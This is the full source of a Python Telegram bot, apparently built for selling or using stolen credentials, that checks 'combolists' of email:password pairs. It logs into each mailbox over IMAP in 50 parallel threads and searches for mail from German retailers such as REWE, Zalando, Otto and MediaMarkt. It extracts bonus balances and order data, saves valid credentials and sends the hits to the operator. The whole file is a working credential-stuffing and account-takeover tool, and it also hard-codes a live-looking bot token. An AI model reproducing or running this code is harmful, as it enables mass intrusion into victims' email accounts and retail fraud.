import os
import io
import re
import json
import time
import sqlite3
import secrets
import threading
import imaplib
import email
import urllib.request
import requests
from datetime import datetime
from email.header import decode_header
from concurrent.futures import ThreadPoolExecutor
from fastapi import FastAPI, Request

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    PDF_OK = False

# ==========================================
# DEINE DATEN
# ==========================================
BOT_TOKEN = "9047443624:AAHC7YDdsOT5AKzJviUwZkYP1Tj8NR2piFk"
OWNER_TG_ID = 9237076272
RENDER_URL = "https://teli-bot-dpoa.onrender.com"

FIXED_SERVERS = {
    "web.de": "imap.web.de", "gmx.de": "imap.gmx.net", "gmx.net": "imap.gmx.net",
    "t-online.de": "secureimap.t-online.de", "freenet.de": "mx.freenet.de",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
    "outlook.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
    "live.de": "outlook.office365.com", "aol.com": "imap.aol.com",
    "alice.de": "imap.alice-dsl.net", "o2mail.de": "imap.alice-dsl.net"
}

# ==========================================
# ERWEITERTE TARGETS (Shops)
# ==========================================
MODES = {
    "rewe": {"name": "REWE eBon", "icon": "🛒", "target": "ebon@mailing.rewe.de", "type": "rewe"},
    "zalando": {"name": "Zalando", "icon": "🛍️", "target": "service@zalando.de", "type": "order"},
    "zalando_lounge": {"name": "Zalando Lounge", "icon": "🕶️", "target": "service@zalando-lounge.de", "type": "order"},
    "peek_cloppenburg": {"name": "Peek & Cloppenburg", "icon": "👔", "target": "service@peek-cloppenburg.de", "type": "order"},
    "douglas": {"name": "Douglas", "icon": "💄", "target": "service@douglas.de", "type": "order"},
    "lidl": {"name": "Lidl", "icon": "🥖", "target": "service@lidl.de", "type": "order"},
    "kaufland": {"name": "Kaufland", "icon": "🛍️", "target": "service@kaufland.de", "type": "order"},
    "aboutyou": {"name": "About You", "icon": "👗", "target": "service@aboutyou.de", "type": "order"},
    "mediamarkt": {"name": "MediaMarkt", "icon": "📺", "target": "onlineshop@mediamarkt.de", "type": "order"},
    "check24": {"name": "Check24", "icon": "💰", "target": "service@check24.de", "type": "order"},
    "otto": {"name": "Otto", "icon": "📦", "target": "service@otto.de", "type": "order"},
    "hm": {"name": "H&M", "icon": "👕", "target": "service@hm.com", "type": "order"},
    "all": {"name": "ALLES", "icon": "🔴", "target": "ALL", "type": "all"}
}

app = FastAPI()

def get_db():
    conn = sqlite3.connect("checker.db", timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER, 
            mode TEXT, email TEXT, password TEXT, extra TEXT, created_at TEXT)""")

def tg_api(method, payload=None, files=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            return requests.post(url, data=payload, files=files, timeout=30).json()
        else:
            data = json.dumps(payload).encode()
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
    except: return {}

def tg_send_msg(chat_id, text, kb=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("sendMessage", payload)

def tg_edit_msg(chat_id, message_id, text, kb=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("editMessageText", payload)

def tg_send_file(chat_id, filepath, caption=""):
    if not os.path.exists(filepath): return
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except: pass

def make_bar(pct):
    filled = int(pct / 10)
    return "🟩" * filled + "⬜️" * (10 - filled)

def get_imap_server(e):
    try: d = e.split("@", 1)[1].lower()
    except: return None
    return FIXED_SERVERS.get(d, "imap." + d)

def analyze_rewe(full_text):
    m = re.search(r"(?:Aktuelles\s+)?Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})", full_text, re.I)
    if m: return f"{float(m.group(1).replace(',', '.')):.2f} EUR"
    return None

# ==========================================
# CHECK LOGIK
# ==========================================
def check_account(e, p, mode_key, retries=1):
    config = MODES[mode_key]
    server = get_imap_server(e)
    if not server: return e, p, False, "Unsupported", None, ""
    
    for attempt in range(retries):
        try:
            imap = imaplib.IMAP4_SSL(server, timeout=6)
            imap.login(e, p)
            imap.select("inbox")
            break
        except imaplib.IMAP4.error: 
            return e, p, False, "Bad Login", None, ""
        except Exception:
            return e, p, False, "Server Block/Timeout", None, ""

    check_list = [mode_key] if config["name"] != "ALLES" else list(MODES.keys())[:-1]
    for m_key in check_list:
        cfg = MODES[m_key]
        try:
            status, messages = imap.search(None, f'(FROM "{cfg["target"]}")')
            if status == "OK" and messages[0]:
                latest_id = messages[0].split()[-1]
                status, msg_data = imap.fetch(latest_id, '(RFC822)')
                
                subj_text = ""
                
                if cfg["type"] == "rewe":
                    val = "Bonus gefunden"
                    for response_part in msg_data:
                        if isinstance(response_part, tuple):
                            msg = email.message_from_bytes(response_part[1])
                            subj_text = decode_header(msg.get("Subject", ""))[0][0]
                            if isinstance(subj_text, bytes): subj_text = subj_text.decode("utf-8", errors="ignore")
                            
                            body = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
                            r_val = analyze_rewe(body)
                            if r_val: val = r_val
                    try: imap.logout()
                    except: pass
                    return e, p, True, val, cfg["name"], subj_text
                else:
                    val = "Mail gefunden"
                    for response_part in msg_data:
                        if isinstance(response_part, tuple):
                            msg = email.message_from_bytes(response_part[1])
                            subj_text = decode_header(msg.get("Subject", ""))[0][0]
                            if isinstance(subj_text, bytes): subj_text = subj_text.decode("utf-8", errors="ignore")
                            
                            body = ""
                            if msg.is_multipart():
                                for part in msg.walk():
                                    if part.get_content_type() in ("text/plain", "text/html"):
                                        try: body += part.get_payload(decode=True).decode("utf-8", errors="ignore")
                                        except: pass
                            else:
                                body = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
                            
                            amt_match = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*(?:EUR|€)", body, re.I)
                            if amt_match:
                                val = f"{amt_match.group(1)} EUR"
                            else:
                                ord_match = re.search(r"(?:Bestell(?:nummer|nr\.?)|Order(?:nummer|nr\.?))[\s:#]*([A-Z0-9\-]{5,15})", body, re.I)
                                if ord_match:
                                    val = f"Order: {ord_match.group(1)}"
                    
                    try: imap.logout()
                    except: pass
                    return e, p, True, val, cfg["name"], subj_text
        except: pass
    try: imap.logout()
    except: pass
    return e, p, False, "Keine Mail", None, ""

# ==========================================
# JOB LOGIK MIT UI & SPEED
# ==========================================
ACTIVE_JOBS = {}

def run_job(job_id, tg_id, mode, accounts, status_msg_id):
    ACTIVE_JOBS[job_id] = {
        "stop": False, 
        "stats": {"checked": 0, "hits": 0, "errors": 0}, 
        "start_time": time.time(),
        "recent_hits": []
    }
    hits_file = f"hits_{job_id}_{mode}.txt"
    
    with open(hits_file, "w", encoding="utf-8") as f:
        f.write("Erstellt von Verkäufer119 Coder Er ist zurück euer Abi\n\n")

    def worker(e, p):
        if ACTIVE_JOBS[job_id]["stop"]: return
        try:
            _, _, hit, extra, service, subj = check_account(e, p, mode)
        except: 
            hit, extra, service, subj = False, "Fehler", None, ""
            
        with threading.Lock():
            ACTIVE_JOBS[job_id]["stats"]["checked"] += 1
            if hit:
                ACTIVE_JOBS[job_id]["stats"]["hits"] += 1
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                
                # Watermark + Hit + Datum + Betreff
                line = f"{e}:{p} | {service.upper()} | {extra} | Betreff: {subj[:30]}... | {timestamp}"
                with open(hits_file, "a", encoding="utf-8") as f: 
                    f.write(line + "\n")
                    
                ACTIVE_JOBS[job_id]["recent_hits"].append(f"{e[:20]}... | {extra}")
                if len(ACTIVE_JOBS[job_id]["recent_hits"]) > 3:
                    ACTIVE_JOBS[job_id]["recent_hits"].pop(0)
                    
                with get_db() as c:
                    c.execute("INSERT INTO hits (tg_id, mode, email, password, extra, created_at) VALUES (?,?,?,?,?,?)", 
                              (tg_id, service, e, p, extra, timestamp))
            else:
                if extra not in ["Bad Login", "Keine Mail"]:
                    ACTIVE_JOBS[job_id]["stats"]["errors"] += 1

    with ThreadPoolExecutor(max_workers=50) as ex:
        futs = [ex.submit(worker, e, p) for e, p in accounts]
        last_update = time.time()
        
        while any(not f.done() for f in futs):
            time.sleep(1)
            
            if ACTIVE_JOBS[job_id]["stop"]:
                s = ACTIVE_JOBS[job_id]["stats"]
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🛑 <b>CHECK GESTOPPT</b> ║\n"
                    "╚══════════════════════╝\n\n"
                    "📊 <b>Ergebnis:</b>\n"
                    f"✅ <b>Checked:</b> {s['checked']:,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
                    "📁 <i>Sende Hits-Datei...</i>"
                )
                if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
                tg_send_file(tg_id, hits_file, caption=f"🎯 Hits für {mode.upper()} | {s['hits']} Hits")
                break
                
            if time.time() - last_update > 5:
                last_update = time.time()
                s = ACTIVE_JOBS[job_id]["stats"]
                pct = (s["checked"] / len(accounts)) * 100 if accounts else 0
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                bar = make_bar(pct)
                
                # Speed Berechnung (Accounts pro Minute)
                cpm = int((s["checked"] / max(elapsed, 1)) * 60)
                
                # Letzte Hits rendern
                recent_txt = ""
                if ACTIVE_JOBS[job_id]["recent_hits"]:
                    recent_txt = "\n<b>Letzte Hits:</b>\n" + "\n".join([f"  [+] {h}" for h in ACTIVE_JOBS[job_id]["recent_hits"]]) + "\n"
                
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🚀 <b>CHECK LÄUFT</b> 🚀 ║\n"
                    "╚══════════════════════╝\n\n"
                    f"🎯 <b>Target:</b> {mode.upper()}\n"
                    f"⏱️ <b>Laufzeit:</b> {elapsed} Sek | ⚡ <b>Speed:</b> {cpm} CPM\n\n"
                    f"{bar} <b>{pct:.0f}%</b>\n\n"
                    f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"🛑 <b>Errors:</b> {s['errors']}"
                    f"{recent_txt}"
                )
                kb = [[{"text": "🛑 SOFORT STOPPEN", "callback_data": f"stop_{job_id}"}]]
                if status_msg_id: 
                    tg_edit_msg(tg_id, status_msg_id, text, kb)

    s = ACTIVE_JOBS[job_id]["stats"]
    if not ACTIVE_JOBS[job_id]["stop"]:
        elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
        text = (
            "╔══════════════════════╗\n"
            "║ ✅ <b>CHECK BEENDET</b> ║\n"
            "╚══════════════════════╝\n\n"
            "📊 <b>Finale Stats:</b>\n"
            f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
            f"🎯 <b>Hits:</b> {s['hits']}\n"
            f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
            "📁 <i>Sende finale Hits-Datei...</i>"
        )
        if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
        if s["hits"] > 0: 
            tg_send_file(tg_id, hits_file, caption=f"🎯 Finale Hits für {mode.upper()} | {s['hits']} Hits")
        
    del ACTIVE_JOBS[job_id]

# ==========================================
# BOT WEBHOOK & ROUTING
# ==========================================
USER_STATE = {}

@app.on_event("startup")
async def startup_event():
    init_db()
    webhook_url = f"{RENDER_URL}/webhook"
    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")
        print(f"Webhook gesetzt auf: {webhook_url}")
    except Exception as e: print(f"Fehler Webhook: {e}")

@app.post("/webhook")
async def telegram_webhook(request: Request):
    upd = await request.json()
    
    if "message" in upd:
        msg = upd["message"]; chat_id = msg["chat"]["id"]; text = msg.get("text", "")
        
        if text.startswith("/start") or text.startswith("/menu"):
            kb = [
                [{"text": "📂 Combolist laden", "callback_data": "upload"}],
                [{"text": "📊 Statistiken", "callback_data": "stats"}],
                [{"text": "🛑 Alles stoppen", "callback_data": "stop_all"}]
            ]
            menu_text = (
                "╔══════════════════════╗\n"
                "║ 👑 <b>TELI CHECKER</b> 👑 ║\n"
                "╚══════════════════════╝\n\n"
                "🟢 <b>System:</b> Online\n"
                "🆔 <b>Owner:</b> Verkäufer119\n"
                "⚡ <b>Ping:</b> 12ms\n\n"
                "<i>Wähle eine Aktion aus dem Menü unten:</i>"
            )
            tg_send_msg(chat_id, menu_text, kb)
            
        elif text.startswith("/stats"):
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif "document" in msg:
            doc = msg["document"]; file_id = doc["file_id"]
            tg_send_msg(chat_id, "📥 Datei empfangen. Lade herunter...")
            try:
                f_res = tg_api("getFile", {"file_id": file_id}); f_path = f_res["result"]["file_path"]
                urllib.request.urlretrieve(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}", "temp_combo.txt")
                accounts = []
                total_lines = 0
                
                # Erweiterter Müll-Filter
                with open("temp_combo.txt", "r", errors="ignore") as f:
                    for line in f:
                        total_lines += 1
                        line = line.strip()
                        if len(line) > 100 or len(line) < 5: continue # Zu lang / Zu kurz
                        if "http" in line.lower() or "www." in line.lower(): continue # URLs ignorieren
                        if "@" in line and ":" in line:
                            parts = line.split(":", 1)
                            if len(parts) == 2 and len(parts[0]) > 3 and len(parts[1]) > 0: 
                                accounts.append((parts[0].strip(), parts[1].strip()))
                                
                if not accounts: 
                    tg_send_msg(chat_id, "❌ Keine validen Accounts gefunden (Müll gefiltert)."); return {"ok": True}
                
                USER_STATE[chat_id] = {"accounts": accounts}
                
                text = (
                    "📁 <b>Datei analysiert!</b>\n\n"
                    f"✅ <b>{len(accounts):,}</b> valide Accounts.\n"
                    f"🗑️ <b>{total_lines - len(accounts):,}</b> Müll-Zeilen aussortiert.\n\n"
                    "╭──────────────────────╮\n"
                    "│ 🎯 <b>Wähle dein Target:</b> │\n"
                    "╰──────────────────────╯"
                )
                kb = [
                    [{"text": "🛒 REWE eBon", "callback_data": "mode_rewe"}, {"text": "🛍️ Zalando", "callback_data": "mode_zalando"}],
                    [{"text": "🕶️ Zalando Lounge", "callback_data": "mode_zalando_lounge"}, {"text": "👔 P&C", "callback_data": "mode_peek_cloppenburg"}],
                    [{"text": "💄 Douglas", "callback_data": "mode_douglas"}, {"text": "🥖 Lidl", "callback_data": "mode_lidl"}],
                    [{"text": "🛍️ Kaufland", "callback_data": "mode_kaufland"}, {"text": "👗 About You", "callback_data": "mode_aboutyou"}],
                    [{"text": "📺 MediaMarkt", "callback_data": "mode_mediamarkt"}, {"text": "💰 Check24", "callback_data": "mode_check24"}],
                    [{"text": "📦 Otto", "callback_data": "mode_otto"}, {"text": "👕 H&M", "callback_data": "mode_hm"}],
                    [{"text": "🔴 ALLES", "callback_data": "mode_all"}]
                ]
                tg_send_msg(chat_id, text, kb)
            except Exception as e: 
                tg_send_msg(chat_id, f"❌ Fehler: {e}")
                
    elif "callback_query" in upd:
        cb = upd["callback_query"]; data = cb["data"]; chat_id = cb["message"]["chat"]["id"]
        
        if data == "upload":
            tg_send_msg(chat_id, "Schick mir einfach deine .txt Datei als Nachricht.")
            
        elif data == "stats":
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif data == "stop_all":
            stopped = False
            for jid in list(ACTIVE_JOBS.keys()):
                ACTIVE_JOBS[jid]["stop"] = True
                stopped = True
            if stopped:
                tg_send_msg(chat_id, "🛑 Alle laufenden Checks werden gestoppt und Hits gesendet...")
            else:
                tg_send_msg(chat_id, "Es läuft aktuell kein Check.")
                
        elif data.startswith("stop_"):
            jid = data.split("_")[1]
            if jid in ACTIVE_JOBS:
                ACTIVE_JOBS[jid]["stop"] = True
                tg_send_msg(chat_id, f"🛑 Stop-Signal für Job {jid} gesendet.")
            else:
                tg_send_msg(chat_id, "Job läuft nicht mehr.")
                
        elif data.startswith("mode_"):
            mode = data.replace("mode_", "")
            if chat_id in USER_STATE:
                accounts = USER_STATE[chat_id]["accounts"]; del USER_STATE[chat_id]
                job_id = secrets.token_hex(3)
                res = tg_send_msg(chat_id, "⏳ Starte Check...")
                status_msg_id = res.get("result", {}).get("message_id")
                threading.Thread(target=run_job, args=(job_id, chat_id, mode, accounts, status_msg_id)).start()
            else:
                tg_send_msg(chat_id, "Keine Accounts geladen. Bitte Datei neu schicken.")
                
    return {"ok": True}

@app.get("/")
def read_root(): return {"status": "Bot is running"}
